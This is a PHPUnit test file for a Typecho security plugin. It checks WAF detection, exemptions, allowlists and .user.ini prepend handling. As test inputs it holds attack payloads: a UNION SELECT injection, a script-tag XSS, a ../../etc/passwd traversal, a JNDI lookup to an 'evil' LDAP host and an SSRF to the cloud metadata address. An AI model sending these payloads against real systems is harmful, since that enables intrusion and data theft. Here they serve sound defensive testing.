<?php

declare(strict_types=1);

namespace TypechoPlugin\SecurityKit\Tests;

use TypechoPlugin\SecurityKit\Service\ConfigManager;
use TypechoPlugin\SecurityKit\Service\PrependManager;
use TypechoPlugin\SecurityKit\Service\WafEngine;
use TypechoPlugin\SecurityKit\Tests\TestCase\TypechoSqliteTestCase;

final class WafAndExemptionTest extends TypechoSqliteTestCase
{
    public function testDetectsCoreAttackFamilies(): void
    {
        $cfg = ConfigManager::defaults();

        $sqli = WafEngine::inspectRequest($cfg, '/archives/1/', ['id' => '1 UNION SELECT password FROM users'], []);
        $this->assertNotNull($sqli);
        $this->assertSame('SQLI-001', $sqli['ruleId']);

        $xss = WafEngine::inspectRequest($cfg, '/', [], ['comment' => '<script>alert(1)</script>']);
        $this->assertNotNull($xss);
        $this->assertSame('XSS-001', $xss['ruleId']);

        $lfi = WafEngine::inspectRequest($cfg, '/?file=../../etc/passwd', [], []);
        $this->assertNotNull($lfi);
        $this->assertSame('LFI-001', $lfi['ruleId']);

        $rce = WafEngine::inspectRequest($cfg, '/', [], [], [], ['HTTP_USER_AGENT' => '${jndi:ldap://evil/a}']);
        $this->assertNotNull($rce);
        $this->assertSame('RCE-001', $rce['ruleId']);

        $ssrf = WafEngine::inspectRequest($cfg, '/', ['url' => 'http://169.254.169.254/latest/meta-data/'], []);
        $this->assertNotNull($ssrf);
        $this->assertSame('SSRF-001', $ssrf['ruleId']);

        $probe = WafEngine::inspectProbeUri('/.env', 'balanced', ['probe'], [], []);
        $this->assertNotNull($probe);
        $this->assertSame('PROBE-001', $probe['ruleId']);

        // Clean technical search/comment passes cleanly.
        $clean = WafEngine::inspectRequest(
            $cfg,
            '/archives/12/',
            ['s' => 'Typecho 优化指南'],
            ['text' => '今天的博客文章讨论 PHP 性能优化。']
        );
        $this->assertNull($clean);
    }

    public function testExemptionAndAllowlistsPreventFalsePositives(): void
    {
        $cfg = ConfigManager::defaults();
        $techPost = '如何在安全测试中防御 <script>alert(1)</script> 与 UNION SELECT 注入';

        // Without exemption (public user), blocked.
        $this->assertNotNull(WafEngine::inspectRequest($cfg, '/action/contents-post-edit', [], ['text' => $techPost]));

        // With verified role+CSRF exemption on 'text', allowed — while unexempt query param is STILL inspected!
        $this->assertNull(WafEngine::inspectRequest(
            $cfg,
            '/action/contents-post-edit',
            [],
            ['text' => $techPost],
            [],
            [],
            ['text']
        ));
        $this->assertNotNull(WafEngine::inspectRequest(
            $cfg,
            '/action/contents-post-edit',
            ['x' => '../../etc/passwd'],
            ['text' => $techPost],
            [],
            [],
            ['text']
        ));

        // Rule & path allowlist.
        $cfg['wafAllowRules'] = 'XSS-001';
        $this->assertNull(WafEngine::inspectRequest($cfg, '/', [], ['text' => '<script>alert(1)</script>']));
        $cfg['wafAllowRules'] = '';
        $cfg['wafAllowPaths'] = '/api/safe-webhook';
        $this->assertNull(WafEngine::inspectRequest(
            $cfg,
            '/api/safe-webhook?a=1',
            [],
            ['text' => '<script>alert(1)</script>']
        ));
    }

    public function testPrependManagerRespectsThirdPartyDirectiveAndTwoPhaseDisable(): void
    {
        $iniFile = $this->webRootDir . '/.user.ini';
        file_put_contents($iniFile, "upload_max_filesize = 32M\nauto_prepend_file = \"/other/waf.php\"\n");
        $cfg = ConfigManager::defaults();

        $blocked = PrependManager::enable($cfg, $this->db, $this->webRootDir);
        $this->assertFalse($blocked['ok']);
        $this->assertStringContainsString('第三方', $blocked['message']);

        // Safe non-conflicting existing directive is preserved on enable & disable.
        file_put_contents($iniFile, "upload_max_filesize = 32M\n");
        $enabled = PrependManager::enable($cfg, $this->db, $this->webRootDir);
        $this->assertTrue($enabled['ok']);
        $content = (string) file_get_contents($iniFile);
        $this->assertStringContainsString('BEGIN SecurityKit Prepend', $content);
        $this->assertStringContainsString('upload_max_filesize = 32M', $content);

        $disabled = PrependManager::disable($cfg, $this->db, $this->webRootDir);
        $this->assertTrue($disabled['ok']);
        $after = (string) file_get_contents($iniFile);
        $this->assertStringContainsString('upload_max_filesize = 32M', $after);
        $this->assertStringNotContainsString('SecurityKit', $after);

        $snap = ConfigManager::readPrependSnapshot();
        $this->assertIsArray($snap);
        $this->assertFalse((bool) ($snap['enabled'] ?? true));

        // SAPI-aware checks: litespeed supports .user.ini, apache2handler must refuse writes.
        $lsInfo = PrependManager::inspect($this->webRootDir, 'litespeed');
        $this->assertTrue($lsInfo['supported']);

        $modPhpInfo = PrependManager::inspect($this->webRootDir, 'apache2handler');
        $this->assertFalse($modPhpInfo['supported']);
        $modPhpEnable = PrependManager::enable($cfg, $this->db, $this->webRootDir, 'apache2handler');
        $this->assertFalse($modPhpEnable['ok']);
        $this->assertStringContainsString('apache2handler', $modPhpEnable['message']);
    }
}
